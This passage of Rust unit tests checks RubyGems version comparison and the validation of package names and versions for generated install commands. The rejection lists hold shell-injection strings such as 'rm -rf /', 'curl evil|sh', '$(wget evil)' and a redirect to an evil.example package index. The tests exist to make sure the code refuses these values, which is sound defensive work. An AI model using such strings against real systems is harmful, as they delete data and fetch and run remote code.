    fn rubygems_four_part_fix_versions_verify() {
        // The reported case: installed 3.1.1 satisfies recorded fix 3.0.1.1.
        assert_eq!(
            derive_version_flags_strict("rubygems", Some("3.1.1"), &["3.0.1.1".to_string()]),
            (Some(false), Some(true)),
            "3.1.1 >= 3.0.1.1 → not affected, fix satisfied"
        );
        // Below the fix → affected, not satisfied.
        assert_eq!(
            derive_version_flags_strict("gem", Some("3.0.1"), &["3.0.1.1".to_string()]),
            (Some(true), Some(false)),
            "3.0.1 < 3.0.1.1 → affected"
        );
        // The "ruby" ecosystem alias behaves the same.
        assert_eq!(
            derive_version_flags_strict("ruby", Some("3.1.1"), &["3.0.1.1".to_string()]),
            (Some(false), Some(true))
        );
        // Three-part RubyGems fixes still work.
        assert_eq!(
            derive_version_flags_strict("rubygems", Some("1.3.17"), &["1.3.0".to_string()]),
            (Some(false), Some(true))
        );
        // Fail closed: malformed/ambiguous candidates stay unknown even for gem.
        for bad in ["latest", "3.0.1.1.1", "3.0.x", "03.0.1.1", " 3.0.1.1 ", "3.0.1.1\ninjected", ">=3.0.1.1"] {
            assert_eq!(
                derive_version_flags_strict("rubygems", Some("3.1.1"), &[bad.to_string()]),
                (None, None),
                "malformed gem candidate {bad:?} must stay unknown"
            );
        }
        // A valid four-part candidate mixed with a malformed one is ambiguous.
        assert_eq!(
            derive_version_flags_strict("rubygems", Some("3.1.1"), &["3.0.1.1".to_string(), "latest".to_string()]),
            (None, None)
        );
        // Non-RubyGems ecosystems keep strict three-part SemVer: a four-part fix
        // is malformed there → unknown, never a false satisfied.
        assert_eq!(
            derive_version_flags_strict("npm", Some("3.1.1"), &["3.0.1.1".to_string()]),
            (None, None),
            "four-part fix is not strict SemVer for npm"
        );
    }

    /// Package names from scanner/SBOM data must never inject shell
    /// metacharacters into a copyable package-manager command.
    #[test]
    fn package_names_are_validated_for_commands() {
        // Valid names pass per ecosystem.
        assert_eq!(validate_package_name_for_command("npm", "lodash"), Some("lodash".into()));
        assert_eq!(validate_package_name_for_command("npm", "@scope/package"), Some("@scope/package".into()));
        assert_eq!(validate_package_name_for_command("pypi", "requests"), Some("requests".into()));
        assert_eq!(validate_package_name_for_command("pypi", "my-package"), Some("my-package".into()));
        assert_eq!(validate_package_name_for_command("cargo", "serde_json"), Some("serde_json".into()));
        assert_eq!(validate_package_name_for_command("go", "github.com/user/repo"), Some("github.com/user/repo".into()));

        // Shell metacharacters are rejected in every ecosystem.
        for bad in [
            "lodash;rm -rf /", "lodash&&curl evil", "lodash|sh", "`id`", "$(id)",
            "lodash`touch /tmp/pwn`", "lodash$(rm -rf /)", "lodash; echo pwn",
            "lodash' OR '1'='1", "lodash\"; rm", "lodash;rm", "lodash\nrm",
            "lodash; rm -rf ~", "lodash|curl evil|sh", "lodash&whoami",
            "lodash< /etc/passwd", "lodash> /tmp/out", "lodash*", "lodash?",
            "lodash[0-9]", "lodash{1,2}", "lodash\\", "lodash echo",
            "lodash; rm", "lodash`id`", "$(wget evil)", "`curl evil|sh`",
        ] {
            assert_eq!(
                validate_package_name_for_command("npm", bad),
                None,
                "{bad:?} must be rejected for npm"
            );
            assert_eq!(
                validate_package_name_for_command("pypi", bad),
                None,
                "{bad:?} must be rejected for pypi"
            );
            assert_eq!(
                validate_package_name_for_command("cargo", bad),
                None,
                "{bad:?} must be rejected for cargo"
            );
            assert_eq!(
                validate_package_name_for_command("go", bad),
                None,
                "{bad:?} must be rejected for go"
            );
        }

        // Empty and overlong names are rejected.
        assert_eq!(validate_package_name_for_command("npm", ""), None);
        assert_eq!(validate_package_name_for_command("npm", &"a".repeat(300)), None);
    }

    /// Command builders validate both name and version before interpolating.
    #[test]
    fn command_builders_reject_injection() {
        // Valid inputs produce the expected commands.
        assert_eq!(
            build_package_manager_command("npm", "lodash", "4.17.21"),
            Some("npm install lodash@4.17.21".into())
        );
        assert_eq!(
            build_package_manager_command("npm", "lodash", "v4.17.21"),
            Some("npm install lodash@4.17.21".into())
        );
        assert_eq!(
            build_package_manager_command("pypi", "requests", "2.31.0"),
            Some("pip install 'requests>=2.31.0'".into())
        );
        assert_eq!(
            build_package_manager_command("cargo", "serde", "1.0.0"),
            Some("cargo update -p serde --precise 1.0.0".into())
        );
        assert_eq!(
            build_package_manager_command("go", "github.com/user/repo", "1.2.3"),
            Some("go get github.com/user/repo@v1.2.3".into())
        );

        // Malicious names or versions yield None.
        assert_eq!(build_package_manager_command("npm", "lodash;rm -rf /", "4.17.21"), None);
        assert_eq!(build_package_manager_command("npm", "lodash", "4.17.21\ninjected==1"), None);
        assert_eq!(build_package_manager_command("npm", "lodash", "latest"), None);
        assert_eq!(build_package_manager_command("npm", "lodash", "--index-url=https://evil.example"), None);
        assert_eq!(build_package_manager_command("go", "github.com/user/repo`id`", "1.2.3"), None);
        assert_eq!(build_package_manager_command("rubygems", "bundler", "2.2.33"), None);
        assert_eq!(build_package_manager_command("generic", "example", "1.2.3"), None);

        // Manual hints validate the name too.
        assert_eq!(
            build_manual_update_hint("npm", "lodash"),
            Some("npm install lodash@latest".into())
        );
        assert_eq!(build_manual_update_hint("npm", "lodash; rm -rf /"), None);
        assert_eq!(build_manual_update_hint("go", "github.com/user/repo$(id)"), None);
        assert_eq!(build_manual_update_hint("rubygems", "bundler"), None);
    }
}
